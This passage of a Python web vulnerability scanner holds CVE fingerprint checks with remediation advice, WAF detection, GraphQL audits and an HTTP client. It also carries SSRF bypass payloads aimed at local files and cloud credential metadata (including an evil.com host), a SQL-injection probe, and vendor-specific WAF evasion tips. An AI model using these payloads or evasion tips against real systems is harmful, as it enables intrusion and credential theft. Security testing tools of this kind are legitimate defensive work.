LFI_PARAMS = [
    "file","page","path","include","module","template","doc","document",
    "folder","root","src","resource","dir","layout","conf","config",
    "lang","language","locale","theme","skin","plugin","component","section",
    "chapter","article","item","view","load","content","data","type","name",
]

# ── SSTI canary payloads (safe, non-destructive) ──────────────────────────────
SSTI_CANARIES = [
    ("{{7*7}}",      "49",  "Jinja2/Twig"),
    ("${7*7}",       "49",  "Freemarker/Velocity"),
    ("<%= 7*7 %>",   "49",  "ERB (Ruby)"),
    ("#{7*7}",       "49",  "Ruby non-ERB"),
    ("*{7*7}",       "49",  "Spring (Java)"),
]

# ── GraphQL introspection query ───────────────────────────────────────────────
GRAPHQL_INTROSPECT = '{"query":"{__schema{types{name}}}"}'
GRAPHQL_BATCH_TEST = '[{"query":"{__typename}"},{"query":"{__typename}"}]'

# ── WAF signatures ────────────────────────────────────────────────────────────
WAF_SIGNATURES = {
    "Cloudflare":   ["cf-ray", "cf-cache-status", "server: cloudflare", "__cfduid"],
    "Akamai":       ["akamai-grn", "x-akamai-transformed", "x-check-cacheable"],
    "Imperva":      ["x-iinfo", "visid_incap", "_incapsula_", "incapsula"],
    "AWS WAF":      ["x-amzn-waf", "awselb", "x-amz-cf-id"],
    "Sucuri":       ["x-sucuri-id", "x-sucuri-cache"],
    "F5 BIG-IP":    ["bigipserver", "x-cnection", "x-wa-info"],
    "ModSecurity":  ["mod_security", "modsec", "x-mod-security"],
    "Barracuda":    ["barra_counter_session", "barracuda"],
    "Fortinet":     ["fortigate", "fortiweb", "x-waf-event-info"],
    "Sophos":       ["x-sxf-cid", "sophosxl"],
    "Azure Front Door": ["x-azure-ref", "x-fd-int-roxy-purgeid", "x-ms-ref"],
    "Fastly":       ["fastly-io-info", "x-served-by: cache-", "x-fastly"],
    "Google Cloud Armor": ["via: 1.1 google", "x-cloud-trace-context"],
    "Wallarm":      ["nginx-wallarm", "x-wallarm"],
    "Reblaze":      ["rbzid", "x-rbz"],
    "StackPath":    ["x-sp-", "stackpath"],
    "DDoS-Guard":   ["__ddg", "ddos-guard", "server: ddos-guard"],
    "NSFocus":      ["nsfocus"],
    "Radware":      ["x-sl-compstate", "rdwr"],
    "Citrix NetScaler": ["ns_af=", "citrix_ns_id", "nsc_"],
}

# ── Cloud metadata IPs ────────────────────────────────────────────────────────
CLOUD_METADATA_TARGETS = {
    "AWS IMDSv1":   "http://169.254.169.254/latest/meta-data/",
    "AWS IMDSv1 IAM": "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "GCP":          "http://metadata.google.internal/computeMetadata/v1/",
    "Azure":        "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
    "DigitalOcean": "http://169.254.169.254/metadata/v1/",
    # v4.7: broadened from SSRFmap's target set
    "Alibaba Cloud": "http://100.100.100.200/latest/meta-data/",
    "Oracle OCI":   "http://169.254.169.254/opc/v2/instance/",
    "GCP (alt host)": "http://169.254.169.254/computeMetadata/v1/",
    "Packet/Equinix": "http://metadata.packet.net/metadata",
}
# GCP/Alibaba/Azure IMDS want a header — surface it in the manual recipe.
CLOUD_METADATA_HEADERS = {
    "GCP":   "Metadata-Flavor: Google",
    "Azure": "Metadata: true",
}

# ── SSRF localhost / scheme bypass payloads (generalised from SSRFmap) ─────────
# 127.0.0.1 and 169.254.169.254 written in forms that often slip past naive
# allow/deny list filters. Used in the manual command hints, not auto-fired.
SSRF_BYPASS_PAYLOADS = [
    "http://127.0.0.1", "http://127.1", "http://0.0.0.0", "http://0177.0.0.1",
    "http://2130706433",            # decimal 127.0.0.1
    "http://0x7f.0x0.0x0.0x1",      # hex
    "http://[::1]", "http://[::ffff:127.0.0.1]",
    "http://localhost#@evil.com", "http://evil.com@127.0.0.1",
    "http://127.0.0.1.nip.io",
    "http://169.254.169.254", "http://[fd00:ec2::254]",   # AWS IMDS IPv6
    "gopher://127.0.0.1:6379/_", "dict://127.0.0.1:11211/", "file:///etc/passwd",
]

# ── CVE fingerprint checks ────────────────────────────────────────────────────
# ── Schema (v5.4) ─────────────────────────────────────────────────────────────
# Each entry may carry:
#   "ranges": version-verification policy consumed by version_in_range():
#       None      → NOT a version-dependent CVE (an exposure / info finding). The
#                   fingerprint alone is the finding; severity is kept as written.
#       []        → version-dependent CVE whose exact vulnerable range is not
#                   encoded here → NEVER auto-confirmed and NEVER auto-cleared;
#                   always reported as a LOW "lead — verify the version".
#       [ {op:bound}, ... ] → compared against the extracted running version.
#                   ops: ge/gt/le/lt/eq. A version matches a dict if it satisfies
#                   ALL ops in it; the list is OR (any dict matching = vulnerable).
#   "kev":    static hint that the CVE is on the CISA KEV catalogue. The live KEV
#             feed (fetch_kev_catalog) is authoritative and overrides this at runtime.
#   "category": override for exposure-style entries (ranges None).
# The verdict logic lives in check_cve_fingerprints(); see v5.4 VERSION-AWARE block.
CVE_CHECKS = [
    {"cve":"CVE-2024-1709","product":"ConnectWise ScreenConnect","severity":"Critical",
     "paths":["/SetupWizard.aspx","/SetupWizard.aspx/"],
     "match":["SetupWizard","ScreenConnect","connectwise"],
     "ranges":[{"lt":"23.9.8"}], "kev":True,
     "detail":"ConnectWise ScreenConnect SetupWizard endpoint exposed — CVE-2024-1709 (auth bypass, CVSS 10.0), fixed in 23.9.8.",
     "remediation":"Upgrade ScreenConnect to 23.9.8+. Block /SetupWizard.aspx at edge."},
    {"cve":"CVE-2023-34362","product":"MOVEit Transfer","severity":"Critical",
     "paths":["/human.aspx","/api/v1/token","/moveit/","/MOVEitTransfer/"],
     "match":["MOVEit","Progress MOVEit","moveit.php"],
     "ranges":[], "kev":True,
     "detail":"MOVEit Transfer login page detected — CVE-2023-34362 (unauthenticated SQLi → RCE). MOVEit build numbers are not read unauthenticated — confirm against the advisory.",
     "remediation":"Apply MOVEit security patches immediately. Restrict public access."},
    {"cve":"CVE-2023-4966","product":"Citrix NetScaler","severity":"Critical",
     "paths":["/oauth/idp/.well-known/openid-configuration","/nf/auth/doAuthentication.do"],
     "match":["citrix","netscaler","ns_af=","NSC_","csg_tunnel"],
     "ranges":[], "kev":True,
     "detail":"Citrix NetScaler detected — CVE-2023-4966 (Citrix Bleed, session-token leak). NetScaler build strings (e.g. 13.1-49.15) are not exposed unauthenticated — confirm the build.",
     "remediation":"Apply Citrix security bulletin CTX579459 patches immediately."},
    {"cve":"CVE-2023-51467","product":"Apache OFBiz","severity":"Critical",
     "paths":["/webtools/control/ProgramExport","/webtools/control/main"],
     "match":["OFBiz","Apache OFBiz","ofbiz"],
     "ranges":[{"lt":"18.12.11"}], "kev":False,
     "detail":"Apache OFBiz detected — CVE-2023-51467 (auth bypass → RCE), fixed in 18.12.11.",
     "remediation":"Upgrade to Apache OFBiz 18.12.11+"},
    {"cve":"EXPOSED","product":"N-Central N-Able","severity":"High","category":"exposed-mgmt-endpoint",
     "paths":["/dms2/services/","/dms/services/ServerMMS2","/mms3/","/dms2/"],
     "match":["ServerMMS","N-central","N-able","ncentral"],
     "ranges":None,
     "detail":"N-Central N-Able MMS service endpoint exposed to the internet — management surface that should never be public (history of unauthenticated RCE). This is an EXPOSURE finding, not a specific CVE claim.",
     "remediation":"Restrict MMS endpoints to internal/WARP only. Apply latest N-Central patches."},
    {"cve":"EXPOSED","product":"IBM PowerVM Novalink","severity":"Medium","category":"exposed-mgmt-endpoint",
     "paths":["/pvm/","/powervm/","/novalink/"],
     "match":["novalink","PowerVM","IBM PowerVM"],
     "ranges":None,
     "detail":"IBM PowerVM Novalink management surface exposed — should be restricted to the management VLAN. EXPOSURE finding, not a specific CVE claim.",
     "remediation":"Restrict Novalink REST API to management VLAN only."},
    {"cve":"EXPOSED","product":"DotNetNuke (DNN)","severity":"Low","category":"outdated-product",
     "paths":["/DesktopModules/","/Portals/"],
     "match":["DotNetNuke","DNN Platform","__dnnVariable"],
     "ranges":None,
     "detail":"DotNetNuke installation detected — historically affected by multiple XSS/injection CVEs. EXPOSURE lead only; confirm the DNN version against advisories before claiming any specific CVE.",
     "remediation":"Upgrade DNN to the latest version; review installed modules."},
    {"cve":"INFO","product":"phpMyAdmin","severity":"High","category":"exposed-panel",
     "paths":["/phpmyadmin/","/pma/","/phpMyAdmin/"],
     "match":["phpMyAdmin","pma_username","PMA_VERSION"],
     "ranges":None,
     "detail":"phpMyAdmin panel publicly accessible",
     "remediation":"Restrict phpMyAdmin to localhost or management IP. Use SSH tunnel."},
    {"cve":"INFO","product":"Spring Boot Actuator","severity":"High","category":"exposed-panel",
     "paths":["/actuator/env","/actuator/mappings","/actuator/beans"],
     "match":["spring","actuator","activeProfiles","classLoader"],
     "ranges":None,
     "detail":"Spring Boot Actuator env endpoint exposed — discloses environment variables",
     "remediation":"Disable Actuator in production or restrict to management port."},
    {"cve":"CVE-2023-38826","product":"Follett Destiny","severity":"Critical",
     "paths":["/common/","/destiny/","/logon.jsp"],
     "match":["Destiny","Follett","Library Manager","destiny/logon"],
     "ranges":[], "kev":False,
     "detail":"Follett Destiny Library Manager detected — CVE-2023-38826/38827 (unauthenticated RCE). Confirm the Destiny version against the advisory.",
     "remediation":"Apply Follett security patches immediately."},
    {"cve":"WordPress User Enum","product":"WordPress","severity":"Medium","category":"user-enumeration",
     "paths":["/wp-json/wp/v2/users","/wp-json/wp/v2/users?per_page=10"],
     "match":['"slug"','"link"','"avatar_urls"','"_links"'],
     "ranges":None,
     "detail":"WordPress REST API leaks user accounts — user enumeration possible",
     "remediation":"Disable user endpoint: add_filter('rest_endpoints', ...) or use plugin."},
    # ── recent high-impact pre-auth products (fingerprint → version-verified CVE) ──
    # ranges are the authoritative vulnerable spans; where a product does not expose
    # its version unauthenticated the verdict falls back to a LOW lead automatically.
    {"cve":"CVE-2023-7028","product":"GitLab","severity":"Critical",
     "paths":["/users/sign_in","/users/password/new"],
     "match":["GitLab","gon.","_gitlab_session"],
     "ranges":[{"ge":"16.1","lt":"16.1.6"},{"ge":"16.2","lt":"16.2.9"},{"ge":"16.3","lt":"16.3.7"},
               {"ge":"16.4","lt":"16.4.5"},{"ge":"16.5","lt":"16.5.6"},{"ge":"16.6","lt":"16.6.4"},
               {"ge":"16.7","lt":"16.7.2"}], "kev":True,
     "detail":"GitLab detected — CVE-2023-7028 (account takeover via password-reset email to attacker address). Affects 16.1–16.7 before the fixed point releases.",
     "remediation":"Upgrade GitLab to 16.7.2/16.6.4/16.5.6+; require MFA; audit reset logs."},
    {"cve":"CVE-2024-23897","product":"Jenkins","severity":"Critical",
     "paths":["/login","/","/cli"],
     "match":["Jenkins","X-Jenkins","jenkins-session","hudson"],
     "ranges":[{"lt":"2.442"}], "kev":False,
     "detail":"Jenkins detected — CVE-2024-23897 (CLI arbitrary file read, pre-auth → secrets → RCE) for ≤2.441 / LTS ≤2.426.2. Version is read from the X-Jenkins response header.",
     "remediation":"Upgrade Jenkins to 2.442 / LTS 2.426.3+; disable CLI; restrict anonymous read."},
    {"cve":"CVE-2023-22515","product":"Atlassian Confluence","severity":"Critical",
     "paths":["/login.action","/setup/setupadministrator.action","/server-info.action"],
     "match":["Confluence","Atlassian","confluence-base-url","com.atlassian"],
     "ranges":[{"ge":"8.0.0","lt":"8.3.3"},{"ge":"8.4.0","lt":"8.4.3"},{"ge":"8.5.0","lt":"8.5.2"}], "kev":True,
     "detail":"Confluence detected — CVE-2023-22515 (broken access control → admin creation). Affects Data Center/Server 8.0.0–8.5.1.",
     "remediation":"Upgrade to a fixed Confluence Data Center/Server release; block /setup/* at the edge."},
    {"cve":"CVE-2024-21887","product":"Ivanti Connect Secure","severity":"Critical",
     "paths":["/dana-na/auth/url_default/welcome.cgi","/dana-na/","/api/v1/configuration"],
     "match":["Pulse Secure","Ivanti","dana-na","Connect Secure","welcome.cgi"],
     "ranges":[], "kev":True,
     "detail":"Ivanti/Pulse Connect Secure detected — CVE-2023-46805 + CVE-2024-21887 (auth-bypass + command injection → pre-auth RCE); also CVE-2025-22457. Confirm the ICS version.",
     "remediation":"Apply Ivanti patches + run the Integrity Checker Tool; rotate all secrets after exposure."},
    {"cve":"CVE-2024-55591","product":"Fortinet FortiOS SSL-VPN","severity":"Critical",
     "paths":["/remote/login","/remote/fgt_lang","/login"],
     "match":["fortigate","forticlient","fortinet","/remote/login"],
     "ranges":[], "kev":True,
     "detail":"Fortinet FortiOS/FortiGate SSL-VPN detected — CVE-2024-55591 (websocket auth bypass → super-admin); also FortiWeb CVE-2025-25257. Confirm the FortiOS build.",
     "remediation":"Upgrade FortiOS per FG-IR advisory; restrict mgmt interface; disable SSL-VPN if unused."},
    {"cve":"CVE-2023-27350","product":"PaperCut MF/NG","severity":"Critical",
     "paths":["/app","/app?service=page/SetupCompleted","/admin"],
     "match":["PaperCut","papercut","SetupCompleted"],
     "ranges":[{"lt":"20.1.7"},{"ge":"21.0","lt":"21.2.11"},{"ge":"22.0","lt":"22.0.9"}], "kev":True,
     "detail":"PaperCut MF/NG detected — CVE-2023-27350 (auth bypass → RCE via scripting) for <20.1.7 / <21.2.11 / <22.0.9.",
     "remediation":"Upgrade PaperCut; restrict admin to internal; block external /app."},
    {"cve":"CVE-2023-26360","product":"Adobe ColdFusion","severity":"Critical",
     "paths":["/CFIDE/administrator/","/CFIDE/adminapi/","/cf_scripts/scripts/ajax/"],
     "match":["ColdFusion","CFIDE","Adobe ColdFusion"],
     "ranges":[], "kev":True,
     "detail":"Adobe ColdFusion detected — CVE-2023-26360 (improper access control → arbitrary file read / RCE, pre-auth). Confirm the ColdFusion update level.",
     "remediation":"Apply ColdFusion update; block /CFIDE/administrator externally."},
    {"cve":"CVE-2025-23006","product":"SonicWall SMA 1000","severity":"Critical",
     "paths":["/","/cgi-bin/welcome","/__api__/v1/logon"],
     "match":["SonicWall","Virtual Office","sma1000","Appliance Management Console"],
     "ranges":[], "kev":True,
     "detail":"SonicWall SMA1000 detected — CVE-2025-23006 (pre-auth deserialization → RCE). Confirm firmware version.",
     "remediation":"Apply SonicWall patch; restrict AMC/management interfaces to trusted networks."},
    {"cve":"CVE-2021-43798","product":"Grafana","severity":"High",
     "paths":["/login","/api/health"],
     "match":["Grafana","grafana_session","grafanaBootData"],
     "ranges":[{"ge":"8.0.0","le":"8.3.0"}], "kev":True,
     "detail":"Grafana detected — CVE-2021-43798 (plugin path traversal → arbitrary file read) for 8.0.0–8.3.0. Version is read from /api/health.",
     "remediation":"Upgrade Grafana ≥8.3.1; disable anonymous org access; restrict /public/plugins."},
    {"cve":"CVE-2025-20337","product":"Cisco ISE","severity":"Critical",
     "paths":["/admin/login.jsp","/admin/"],
     "match":["Identity Services Engine","Cisco ISE","ciscoise"],
     "ranges":[], "kev":False,
     "detail":"Cisco Identity Services Engine detected — CVE-2025-20337 (pre-auth RCE as root). Confirm version against advisory.",
     "remediation":"Apply Cisco ISE patch; restrict admin portal to management network."},
    # ── v5.4: additional vetted KEV-listed pre-auth products ──
    {"cve":"CVE-2024-3400","product":"Palo Alto GlobalProtect","severity":"Critical",
     "paths":["/global-protect/login.esp","/ssl-vpn/hipreport.esp","/global-protect/portal/css/login.css"],
     "match":["GlobalProtect","global-protect","PanGPA","SSL-VPN Portal"],
     "ranges":[], "kev":True,
     "detail":"Palo Alto GlobalProtect portal detected — CVE-2024-3400 (unauthenticated OS command injection in PAN-OS with GlobalProtect + telemetry). Confirm the PAN-OS maintenance release.",
     "remediation":"Apply the PAN-OS hotfix; disable device telemetry if unpatched; rotate credentials/keys."},
    {"cve":"CVE-2023-20198","product":"Cisco IOS XE Web UI","severity":"Critical",
     "paths":["/webui/logoutconfirm.html?logon_hash=1","/webui/"],
     "match":["ios xe","cisco ios xe","webui_wsma"],
     "ranges":[], "kev":True,
     "detail":"Cisco IOS XE Web UI exposed — CVE-2023-20198 (privilege escalation → full admin, mass-exploited). The Web UI should never face the internet.",
     "remediation":"Disable the HTTP/HTTPS server (no ip http server / secure-server); restrict to mgmt."},
    {"cve":"CVE-2023-49103","product":"ownCloud graphapi","severity":"High",
     "paths":["/apps/graphapi/vendor/microsoft/microsoft-graph/tests/GetPhpInfo.php","/owncloud/"],
     "match":["ownCloud","owncloud","graphapi"],
     "ranges":[], "kev":True,
     "detail":"ownCloud detected — CVE-2023-49103 (graphapi app leaks PHP env incl. admin password/secrets via phpinfo). Confirm the graphapi app version.",
     "remediation":"Update the graphapi app; delete GetPhpInfo.php; rotate ownCloud secrets & keys."},
    {"cve":"CVE-2024-0204","product":"Fortra GoAnywhere MFT","severity":"Critical",
     "paths":["/goanywhere/auth/Login.xhtml","/goanywhere/","/goanywhere/images/favicon.ico"],
     "match":["GoAnywhere","goanywhere"],
     "ranges":[{"lt":"7.4.1"}], "kev":True,
     "detail":"Fortra GoAnywhere MFT detected — CVE-2024-0204 (authentication bypass → admin account creation) before 7.4.1.",
     "remediation":"Upgrade GoAnywhere MFT to 7.4.1+; restrict the admin console."},
    {"cve":"CVE-2023-34048","product":"VMware vCenter","severity":"Critical",
     "paths":["/ui/","/websso/","/sdk"],
     "match":["vSphere","vCenter","VMware"],
     "ranges":[], "kev":True,
     "detail":"VMware vCenter detected — CVE-2023-34048 (DCERPC out-of-bounds write → RCE). Confirm the vCenter build; the DCERPC vector is not HTTP-testable from here.",
     "remediation":"Apply the vCenter security patch; restrict management network access."},
]

SEV_ORDER = {"Critical":0,"High":1,"Medium":2,"Low":3,"Info":4}
SEV_EMOJI = {"Critical":"🔴","High":"🟠","Medium":"🟡","Low":"🔵","Info":"⚪"}

# ── Data models ───────────────────────────────────────────────────────────────
@dataclass
class ScanResult:
    target:        str
    timestamp:     str = field(default_factory=lambda: datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"))
    subdomains:    list = field(default_factory=list)
    dns_records:   dict = field(default_factory=dict)
    live_hosts:    list = field(default_factory=list)
    technologies:  dict = field(default_factory=dict)
    findings:      list = field(default_factory=list)
    passed:        list = field(default_factory=list)
    routes:        list = field(default_factory=list)
    endpoints:     list = field(default_factory=list)
    oauth_params:  list = field(default_factory=list)
    parameters:    list = field(default_factory=list)
    waf_detected:  dict = field(default_factory=dict)
    ai_triage:     list = field(default_factory=list)
    ai_plan:       str  = ""
    ai_analysis:   str  = ""
    summary:       dict = field(default_factory=dict)

# ── HTTP infrastructure: shared client, rate limiter, retry, concurrency ───────
# Runtime config — set once in main() via configure_http(). Sensible defaults so
# the module is still importable/usable without an explicit configure call.
HTTP_CFG = {
    "threads":  20,     # ThreadPoolExecutor workers for concurrent fan-out
    "rate":     0.0,    # global requests/sec cap (0 = unlimited)
    "retries":  2,      # retry attempts on transient network errors
    "timeout":  TIMEOUT,
    "active":   False,  # gate for intrusive (injection) probes
    "verbose":  False,
}

class _RateLimiter:
    """Thread-safe token bucket. rate<=0 means unlimited (no blocking)."""
    def __init__(self, rate: float):
        self.rate = rate
        self.capacity = max(rate, 1.0)
        self.tokens = self.capacity
        self.updated = time.monotonic()
        self._lock = __import__("threading").Lock()

    def acquire(self):
        if self.rate <= 0:
            return
        with self._lock:
            now = time.monotonic()
            self.tokens = min(self.capacity, self.tokens + (now - self.updated) * self.rate)
            self.updated = now
            if self.tokens < 1.0:
                sleep_for = (1.0 - self.tokens) / self.rate
                time.sleep(sleep_for)
                self.tokens = 0.0
                self.updated = time.monotonic()
            else:
                self.tokens -= 1.0

_RL = _RateLimiter(0.0)
_CLIENT = None
_CLIENT_LOCK = __import__("threading").Lock()

def configure_http(threads=None, rate=None, retries=None, timeout=None, active=None,
                   verbose=None):
    global _RL
    if threads is not None:  HTTP_CFG["threads"] = max(1, int(threads))
    if rate    is not None:  HTTP_CFG["rate"]    = float(rate)
    if retries is not None:  HTTP_CFG["retries"] = max(0, int(retries))
    if timeout is not None:  HTTP_CFG["timeout"] = int(timeout)
    if active  is not None:  HTTP_CFG["active"]  = bool(active)
    if verbose is not None:  HTTP_CFG["verbose"] = bool(verbose)
    _RL = _RateLimiter(HTTP_CFG["rate"])

def _get_client():
    """Lazily build one shared httpx.Client (connection pooling + HTTP/2)."""
    global _CLIENT
    if not HAS_HTTPX:
        return None
    if _CLIENT is None:
        with _CLIENT_LOCK:
            if _CLIENT is None:
                limits = httpx.Limits(max_connections=max(HTTP_CFG["threads"] * 2, 40),
                                      max_keepalive_connections=max(HTTP_CFG["threads"], 20))
                try:
                    _CLIENT = httpx.Client(http2=True, verify=True, limits=limits,
                                           trust_env=False, headers=BROWSER_HEADERS)
                except Exception:
                    # h2 not installed → fall back to HTTP/1.1
                    _CLIENT = httpx.Client(http2=False, verify=True, limits=limits,
                                           trust_env=False, headers=BROWSER_HEADERS)
    return _CLIENT

def close_client():
    global _CLIENT
    if _CLIENT is not None:
        try: _CLIENT.close()
        except Exception: pass
        _CLIENT = None

def http_get(url: str, headers: dict = None, follow: bool = True, timeout: int = None,
             method: str = "GET", body: str = None):
    """Single HTTP request through the shared client, with rate limiting + retry.

    Returns (status_code, headers_dict, body_bytes). Raises ConnectionError on
    unrecoverable failure (callers already wrap this in try/except)."""
    timeout = timeout or HTTP_CFG["timeout"]
    h = dict(BROWSER_HEADERS)
    if headers:
        h.update(headers)
    attempts = HTTP_CFG["retries"] + 1
    last_err = None

    for attempt in range(attempts):
        _RL.acquire()
        try:
            if HAS_HTTPX:
                client = _get_client()
                if method == "POST":
                    r = client.post(url, headers=h, timeout=timeout,
                                    follow_redirects=follow, content=body)
                else:
                    r = client.request(method, url, headers=h, timeout=timeout,
                                       follow_redirects=follow)
                return r.status_code, dict(r.headers), r.content
            else:
                import urllib.request as ur, urllib.error as ue, ssl as _ssl
                ctx = _ssl.create_default_context()
                req = ur.Request(url, headers=h, data=body.encode() if body else None, method=method)
                try:
                    with ur.urlopen(req, context=ctx, timeout=timeout) as resp:
                        return resp.status, {k.lower(): v for k,v in resp.headers.items()}, resp.read()
                except ue.HTTPError as e:
                    body_r = b""
                    try: body_r = e.read()
                    except Exception: pass
                    hdrs = {k.lower(): v for k,v in e.headers.items()} if e.headers else {}
                    return e.code, hdrs, body_r
        except Exception as e:
            last_err = e
            # Retry only transient classes; honour a short exponential backoff.
            if attempt < attempts - 1:
                time.sleep(min(0.5 * (2 ** attempt), 4.0) + random.random() * 0.2)
                continue
    raise ConnectionError(str(last_err))

def threaded_map(fn, items, workers: int = None, label: str = ""):
    """Run fn over items concurrently; return list of (item, result|None).

    Exceptions from fn are swallowed (result=None) so one bad host never aborts
    a whole phase — matching the tool's existing best-effort philosophy."""
    items = list(items)
    if not items:
        return []
    workers = workers or HTTP_CFG["threads"]
    workers = max(1, min(workers, len(items)))
    out = []
    with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as ex:
        futures = {ex.submit(fn, it): it for it in items}
        for fut in concurrent.futures.as_completed(futures):
            it = futures[fut]
            try:
                out.append((it, fut.result()))
            except Exception as e:
                if HTTP_CFG["verbose"]:
                    console.print(f"  [dim]! {label} {it}: {e}[/dim]" if HAS_RICH else f"  ! {label} {it}: {e}")
                out.append((it, None))
    return out

def norm_headers(hdrs: dict) -> dict:
    return {k.lower(): v for k,v in hdrs.items()}

def is_html(ct: str, body: bytes) -> bool:
    if "text/html" in (ct or "").lower(): return True
    snip = body[:300].lower()
    return b"<!doctype" in snip or b"<html" in snip

def is_waf_challenge(status: int, headers: dict, body: bytes) -> tuple:
    h = norm_headers(headers)
    body_text = body[:3000].decode("utf-8", "replace").lower()
    if status == 403:
        if "attention required! | cloudflare" in body_text or "cf-ray" in h: return True,"Cloudflare"
        if "incapsula" in body_text or "imperva" in body_text: return True,"Imperva"
        if "akamai" in body_text: return True,"Akamai"
    if status in (429,503):
        if "just a moment..." in body_text or "checking your browser" in body_text: return True,"Cloudflare"
    return False,""

# ── NEW: WAF Fingerprinting ───────────────────────────────────────────────────
def fingerprint_waf(url: str) -> dict:
    """
    Detect WAF vendor by checking response headers, cookies, and body signatures.
    Also sends a mild SQLi probe to trigger a WAF block page for confirmation.
    Returns: {"vendor": str, "confidence": str, "bypass_tips": list}
    """
    result = {"vendor": None, "confidence": "none", "bypass_tips": []}

    # Passive header check on normal request
    try:
        status, hdrs, body = http_get(url, timeout=8)
        h = norm_headers(hdrs)
        all_header_str = " ".join(f"{k}: {v}" for k,v in h.items()).lower()
        body_text = body[:2000].decode("utf-8","replace").lower()

        for vendor, sigs in WAF_SIGNATURES.items():
            for sig in sigs:
                if sig.lower() in all_header_str or sig.lower() in body_text:
                    result["vendor"] = vendor
                    result["confidence"] = "medium"
                    break
            if result["vendor"]:
                break
    except Exception:
        pass

    # Active probe: send SQLi canary to trigger WAF
    try:
        probe_url = url.rstrip("/") + "/?id=1'%20OR%20'1'='1"
        status2, hdrs2, body2 = http_get(probe_url, timeout=8)
        h2 = norm_headers(hdrs2)
        body2_text = body2[:2000].decode("utf-8","replace").lower()

        if status2 in (403, 406, 429, 503):
            # Confirm vendor from block page
            if "cloudflare" in body2_text or h2.get("cf-ray"):
                result["vendor"] = "Cloudflare"
                result["confidence"] = "high"
            elif "akamai" in body2_text:
                result["vendor"] = "Akamai"
                result["confidence"] = "high"
            elif "imperva" in body2_text or "incapsula" in body2_text:
                result["vendor"] = "Imperva"
                result["confidence"] = "high"
            elif result["vendor"] is None:
                result["vendor"] = "Unknown WAF"
                result["confidence"] = "low"
    except Exception:
        pass

    # Add bypass tips per vendor.
    # Order matters (arsenal WAF-evaluation order): most engagements succeed at
    # step 1-2 because the WAF and origin disagree on what a "valid" request is.
    #   1) encoding tricks  2) parser quirks  3) protocol-level  4) vendor-specific
    if result["vendor"]:
        GENERIC_ORDER = [
            "1. ENCODING: case-vary (SeLeCt), URL-encode once then twice (%2527), "
            "unicode-escape (\\u003c), HTML-entity (&#x3c;), UTF-8 overlong (%c0%ae).",
            "2. PARSER QUIRK: switch Content-Type (application/json ↔ x-www-form-urlencoded), "
            "JSON \\u escapes mid-keyword, multipart/form-data boundary tricks, XML namespace.",
            "3. PROTOCOL: try HTTP/1.1 vs HTTP/2 (WAF may inspect only one), add a second "
            "duplicate param (HPP: ?id=1&id=2), X-Original-URL / X-Rewrite-URL, Host-header injection.",
            "4. ACCESS-PATH: 403→302/405 path-norm + method tampering (see --access-bypass).",
        ]
        tips = {
            "Cloudflare": [
                "cdn-cgi: origin-IP disclosure — find the real origin (Shodan/censys ssl.cert.serial) and hit it directly, skipping the WAF entirely.",
                "Chunked Transfer-Encoding + body split; HTTP/2 CL.0 desync on older origins.",
                "Unicode confusables for blocked keywords; nested URL-encoding of payload.",
            ],
            "Akamai": [
                "Whitespace inside SQL keywords (SE%09LECT); HTTP parameter pollution ?id=1&id=2.",
                "True-Client-IP / X-Akamai-* trusted headers; try PUT/PATCH where GET is filtered.",
            ],
            "Imperva": [
                "Comment injection SE/**/LECT; double URL-encode (%2527); multipart/form-data POST body.",
                "visid_incap cookie pinning — vary it; try application/json where form-encoded is filtered.",
            ],
            "AWS WAF": [
                "Size-based rule gap: pad the body past the WAF inspection limit (8KB/body) so the payload lands after the inspected prefix.",
                "JSON body with nested/escaped keyword; mixed-case; URL-encoded.",
            ],
            "F5 BIG-IP": [
                "ASM signature gaps: parameter-name pollution, overlong UTF-8, request smuggling on older TMOS.",
                "'Request Rejected / support id' page is a 200 block — vary encoding until status/body changes.",
            ],
            "Fastly": [
                "VCL cache quirks: path-normalisation Web-Cache-Deception; vary Host/X-Forwarded-Host.",
            ],
        }
        result["bypass_tips"] = tips.get(result["vendor"], []) + GENERIC_ORDER

    return result

# ── NEW: GraphQL full audit ───────────────────────────────────────────────────
def audit_graphql(base_url: str) -> list:
    """
    Test GraphQL endpoints for:
    1. Introspection enabled (info leak)
    2. Batching attack (rate-limit bypass)
    3. Alias amplification
    4. Unauthenticated __typename access
    """
    findings = []
    gql_paths = ["/graphql", "/api/graphql", "/graph", "/graphiql", "/gql", "/query"]

    for path in gql_paths:
        url = base_url.rstrip("/") + path

        # 1. Introspection check
        try:
            status, hdrs, body = http_get(
                url, method="POST",
                headers={"Content-Type": "application/json"},
                body=GRAPHQL_INTROSPECT, timeout=10
            )
            if status == 200:
                text = body.decode("utf-8","replace")
                if '"__schema"' in text or '"types"' in text:
                    # Count exposed types
                    type_count = text.count('"name"')
                    findings.append({
                        "severity": "Medium",
                        "category": "graphql",
                        "title": f"GraphQL introspection enabled at {path}",
                        "url": url,
                        "evidence": f"Schema exposed with ~{type_count} type definitions",
                        "command": f'curl -s -X POST -H "Content-Type: application/json" -d \'{GRAPHQL_INTROSPECT}\' "{url}"',
                        "remediation": "Disable introspection in production: use depthLimit or disableIntrospection()",
                    })

                    # 2. Batching attack test
                    try:
                        st2, _, b2 = http_get(
                            url, method="POST",
                            headers={"Content-Type": "application/json"},
                            body=GRAPHQL_BATCH_TEST, timeout=8
                        )
                        b2_text = b2.decode("utf-8","replace")
                        if st2 == 200 and '"data"' in b2_text and b2_text.count('"data"') >= 2:
                            findings.append({
                                "severity": "Low",
                                "category": "graphql",
                                "title": f"GraphQL batching enabled — rate-limit bypass possible",
                                "url": url,
                                "evidence": "Batch array of 2 queries accepted in one request",
                                "command": f'curl -s -X POST -H "Content-Type: application/json" -d \'{GRAPHQL_BATCH_TEST}\' "{url}"',
                                "remediation": "Disable query batching or enforce per-query rate limiting",
                            })
                    except Exception:
                        pass

                elif '"errors"' in text and '"GRAPHQL_VALIDATION_FAILED"' not in text:
                    findings.append({
                        "severity": "Info",
                        "category": "graphql",
                        "title": f"GraphQL endpoint found at {path} (introspection blocked)",
                        "url": url,
                        "evidence": f"HTTP {status}, introspection returned error",
                        "command": f'curl -s -X POST -H "Content-Type: application/json" -d \'{GRAPHQL_INTROSPECT}\' "{url}"',
                        "remediation": "Confirm introspection is fully disabled in all environments",
                    })
        except Exception:
            pass

    return findings

# ── NEW: SSRF detection ───────────────────────────────────────────────────────
def detect_ssrf_params(base_url: str, ssrf_callback: str = "") -> list:
    """
